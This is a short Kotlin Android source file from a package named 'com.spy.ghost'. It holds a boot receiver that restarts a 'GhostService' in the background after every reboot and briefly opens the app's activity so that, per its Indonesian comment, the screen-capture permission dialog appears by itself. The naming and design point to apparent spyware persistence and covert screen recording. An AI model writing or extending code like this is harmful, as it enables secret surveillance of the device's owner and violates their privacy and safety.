package com.spy.ghost

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(ctx: Context, intent: Intent) {
        Ghost.ctx = ctx.applicationContext
        val i = Intent(ctx, GhostService::class.java).setAction(GhostService.A_START)
        if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(i) else ctx.startService(i)

        // Buka activity sebentar supaya dialog izin capture muncul sendiri
        try {
            val ui = Intent(ctx, MainActivity::class.java)
                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_NO_ANIMATION)
            ctx.startActivity(ui)
        } catch (_: Exception) {}
    }
}
